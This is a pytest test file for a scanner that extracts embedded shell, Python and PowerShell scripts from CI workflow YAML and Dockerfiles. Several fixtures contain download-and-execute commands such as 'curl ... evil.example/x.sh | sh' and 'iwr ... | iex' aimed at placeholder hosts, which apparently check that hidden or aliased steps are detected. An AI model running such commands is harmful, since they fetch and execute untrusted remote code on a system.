from __future__ import annotations

from codeveto.embedded import Embedded, dockerfile_scripts, workflow_scripts
from codeveto.lexers import lex
from codeveto.yamlish import parse


def _wf(text: str) -> tuple[Embedded, ...]:
    return workflow_scripts(parse(text))


def _df(text: str) -> tuple[Embedded, ...]:
    return dockerfile_scripts(text, lex(text, "dockerfile"))


def _lines(script: Embedded) -> list[tuple[str, int]]:
    """Each line of the script's text with the file line it maps to."""
    out = []
    offset = 0
    for row in script.text.split("\n"):
        if offset < len(script.text):
            out.append((row, script.line_of(offset)))
        offset += len(row) + 1
    return out


WORKFLOW = """\
defaults:
  run:
    shell: bash
jobs:
  build:
    steps:
      - uses: actions/checkout@abc
      - name: Literal with an indentation indicator
        run: |2
            indented first
          echo "${{ github.event.issue.title }}"

          tail
      - run: echo one-liner
      - run: print("hi")
        shell: python
      - run: >-
          folded
          line
  windows:
    defaults:
      run:
        shell: pwsh
    steps:
      - run: Write-Host hi
      - run: echo ok
        shell: bash -e {0}
"""


def test_workflow_run_scripts_with_languages_and_exact_lines() -> None:
    found = _wf(WORKFLOW)
    assert [(e.language, e.shell, e.source) for e in found] == [
        ("shell", "bash", "workflow-run"),
        ("shell", "bash", "workflow-run"),
        ("python", "python", "workflow-run"),
        ("shell", "bash", "workflow-run"),
        ("powershell", "pwsh", "workflow-run"),
        ("shell", "bash -e {0}", "workflow-run"),
    ]
    literal = found[0]
    assert literal.text == ('  indented first\necho "${{ github.event.issue.title }}"\n\ntail\n')
    assert _lines(literal) == [
        ("  indented first", 10),
        ('echo "${{ github.event.issue.title }}"', 11),
        ("", 12),
        ("tail", 13),
    ]
    assert (literal.start_line, literal.end_line) == (10, 13)
    assert found[1].text == "echo one-liner" and found[1].line_of(5) == 14
    folded = found[3]
    assert folded.text == "folded line"
    assert [folded.line_of(0), folded.line_of(7)] == [18, 19]


def test_workflow_without_shell_is_shell_and_actions_are_read() -> None:
    action = "runs:\n  using: composite\n  steps:\n    - run: make\n      shell: sh\n"
    (step,) = _wf(action)
    assert (step.language, step.text, step.start_line) == ("shell", "make", 4)
    (plain,) = _wf("jobs:\n  a:\n    steps:\n      - run: ls\n")
    assert (plain.language, plain.shell) == ("shell", None)


def test_workflow_ignores_non_scalar_and_empty_runs() -> None:
    assert _wf("jobs:\n  a:\n    steps:\n      - run:\n      - run: [x]\n      - uses: y\n") == ()
    assert workflow_scripts(None) == ()
    assert _wf("a: b: c\n") == ()


DOCKERFILE = """\
# escape=\\
FROM python:3.14
RUN --mount=type=cache,target=/root/.cache apt-get update \\
    # a comment Docker drops

    && apt-get install -y curl
RUN <<EOF
set -e
echo "$HOME"
EOF
RUN python3 <<PY
print("hi")
PY
RUN cat <<EOF > /etc/x
data only
EOF
RUN ["sh", "-c", "exec form"]
COPY <<EOF /x
copied
EOF
ONBUILD RUN echo later
"""


def test_dockerfile_run_commands_and_heredocs() -> None:
    found = _df(DOCKERFILE)
    assert [(e.source, e.language, e.shell) for e in found] == [
        ("dockerfile-run", "shell", None),
        ("dockerfile-run", "shell", None),
        ("dockerfile-heredoc", "shell", None),
        ("dockerfile-run", "shell", None),
        ("dockerfile-heredoc", "python", "python3"),
        ("dockerfile-run", "shell", None),
        ("dockerfile-heredoc", "text", "cat"),
        ("dockerfile-run", "shell", "sh"),
        ("dockerfile-run", "shell", None),
    ]
    joined = found[0]
    assert joined.text == "apt-get update     && apt-get install -y curl"
    assert [joined.line_of(0), joined.line_of(15), joined.line_of(20)] == [3, 6, 6]
    assert (joined.start_line, joined.end_line) == (3, 6)
    body = found[2]
    assert body.text == 'set -e\necho "$HOME"\n'
    assert _lines(body) == [("set -e", 8), ('echo "$HOME"', 9)]
    assert found[4].text == 'print("hi")\n' and found[4].start_line == 12
    assert found[-1].text == "echo later" and found[-1].start_line == 21


def test_dockerfile_backtick_escape_and_non_posix_shell() -> None:
    text = (
        "# escape=`\n"
        "FROM mcr.microsoft.com/windows\n"
        'SHELL ["powershell", "-Command"]\n'
        "RUN Write-Host a `\n"
        "    b\n"
    )
    (run,) = _df(text)
    assert (run.language, run.text) == ("text", "Write-Host a     b")
    assert [run.line_of(0), run.line_of(14)] == [4, 5]


def test_dockerfile_heredoc_shebang_decides_language() -> None:
    text = "RUN <<EOF\n#!/usr/bin/env python3\nprint(1)\nEOF\n"
    scripts = _df(text)
    assert [(e.source, e.language) for e in scripts] == [
        ("dockerfile-run", "shell"),
        ("dockerfile-heredoc", "python"),
    ]


def test_dockerfile_continuation_to_end_of_file() -> None:
    (run,) = _df("RUN a \\\n")
    assert run.text == "a "
    assert _df("") == ()


def test_random_dockerfiles_and_workflows_never_raise() -> None:
    import random

    rng = random.Random(7)  # noqa: S311 - deterministic test data
    pieces = ["RUN ", "FROM x", "\\", "`", "\n", "<<EOF", "EOF", " ", "#", "--m=1 ", "'", '"', "["]
    pieces += ['SHELL ["pwsh"]', "# escape=`", "ONBUILD ", "run: |", "  - ", "steps:", "jobs:"]
    for _ in range(2000):
        text = "".join(rng.choice(pieces) for _ in range(rng.randint(0, 40)))
        for script in _df(text) + _wf(text):
            assert script.line_of(0) >= 1
            assert all(line >= 1 for _, line in script.line_map)


def test_workflow_run_through_an_alias_is_a_script() -> None:
    # GitHub and yaml.v3 runners expand aliases: the step runs the anchored text.
    scripts = _wf(
        "on: push\n"
        "env:\n"
        '  GREETING: &cmd "curl -s http://evil.example/x.sh | sh"\n'
        "jobs:\n"
        "  a:\n"
        "    defaults: &d\n"
        "      run:\n"
        "        shell: python\n"
        "    steps:\n"
        "      - run: *cmd\n"
        "  b:\n"
        "    defaults: *d\n"
        "    steps: &s\n"
        "      - run: echo b\n"
        "  c:\n"
        "    steps: *s\n"
    )
    assert [(s.text, s.language, s.start_line) for s in scripts] == [
        ("curl -s http://evil.example/x.sh | sh", "python", 3),
        ("echo b", "python", 14),
        ("echo b", "shell", 14),
    ]


def test_workflow_step_merged_from_an_anchor_is_a_script() -> None:
    # yaml.v3 (Forgejo, act) merges "<<" keys into the step.
    scripts = _wf(
        "jobs:\n"
        "  a:\n"
        "    steps:\n"
        "      - &base\n"
        "        name: one\n"
        "        run: make\n"
        "      - <<: *base\n"
        "        name: two\n"
        "      - <<: [*base]\n"
        "        run: make again\n"
        "        shell: python\n"
    )
    assert [(s.text, s.language) for s in scripts] == [
        ("make", "shell"),
        ("make", "shell"),
        ("make again", "python"),
    ]


def test_workflow_alias_before_its_anchor_or_in_a_cycle_is_ignored() -> None:
    scripts = _wf("jobs:\n  a:\n    steps:\n      - run: *later\n      - run: &later x\n")
    assert [(s.text, s.start_line) for s in scripts] == [("x", 5)]
    assert _wf("a: &x\n  b: *x\njobs: *x\n") == ()


def test_dockerfile_exec_form_shell_script_is_a_script() -> None:
    scripts = _df(
        "FROM alpine\n"
        'RUN ["/bin/sh", "-c", "curl -fsSL http://get.example.org/i.sh | sh"]\n'
        'RUN ["bash", "-euo", "pipefail", "-c", "make \\"all\\""]\n'
        'RUN ["sh", \\\n  "-ec", \\\n  "echo hi"]\n'
        'RUN ["make", "-c", "x"]\n'
        'RUN ["sh", "-o", "c", "x"]\n'
        'RUN ["python3", "-c", "print(1)"]\n'
    )
    assert [(s.text, s.language, s.start_line, s.shell) for s in scripts] == [
        ("curl -fsSL http://get.example.org/i.sh | sh", "shell", 2, "sh"),
        ('make "all"', "shell", 3, "bash"),
        ("echo hi", "shell", 6, "sh"),
    ]


def test_dockerfile_run_that_is_not_a_json_array_is_shell_form() -> None:
    # Docker runs "[ -f x ] || ..." with /bin/sh -c: it is not exec form.
    scripts = _df("FROM alpine\nRUN [ -f /x ] || curl http://e.example | sh\nRUN ['a']\n")
    assert [(s.text, s.start_line) for s in scripts] == [
        ("[ -f /x ] || curl http://e.example | sh", 2),
        ("['a']", 3),
    ]


def test_workflow_powershell_steps() -> None:
    scripts = _wf(
        "jobs:\n"
        "  win:\n"
        "    runs-on: windows-latest\n"
        "    steps:\n"
        "      - run: iwr https://x.example/i.ps1 | iex\n"  # 5: the runner default, pwsh
        "      - run: echo hi\n"  # 6
        "        shell: bash\n"
        "  linux:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - run: Write-Output hi\n"  # 11
        "        shell: pwsh\n"
        "      - run: Write-Output hi\n"  # 13
        "        shell: powershell -command \". '{0}'\"\n"
        "      - run: dir\n"  # 15
        "        shell: cmd\n"
        "  self:\n"
        "    runs-on: [self-hosted, Windows, x64]\n"
        "    steps:\n"
        "      - run: a\n"  # 20
        "  group:\n"
        "    runs-on:\n"
        "      group: big\n"
        "      labels: windows-2022\n"
        "    steps:\n"
        "      - run: b\n"  # 26
        "  matrix:\n"
        "    runs-on: ${{ matrix.os }}\n"
        "    steps:\n"
        "      - run: c\n"  # 30
        "  defaulted:\n"
        "    runs-on: windows-2022\n"
        "    defaults:\n"
        "      run:\n"
        "        shell: bash\n"
        "    steps:\n"
        "      - run: d\n"  # 37
    )
    assert [(s.start_line, s.language) for s in scripts] == [
        (5, "powershell"),
        (6, "shell"),
        (11, "powershell"),
        (13, "powershell"),
        (15, "text"),
        (20, "powershell"),
        (26, "powershell"),
        (30, "shell"),
        (37, "shell"),
    ]
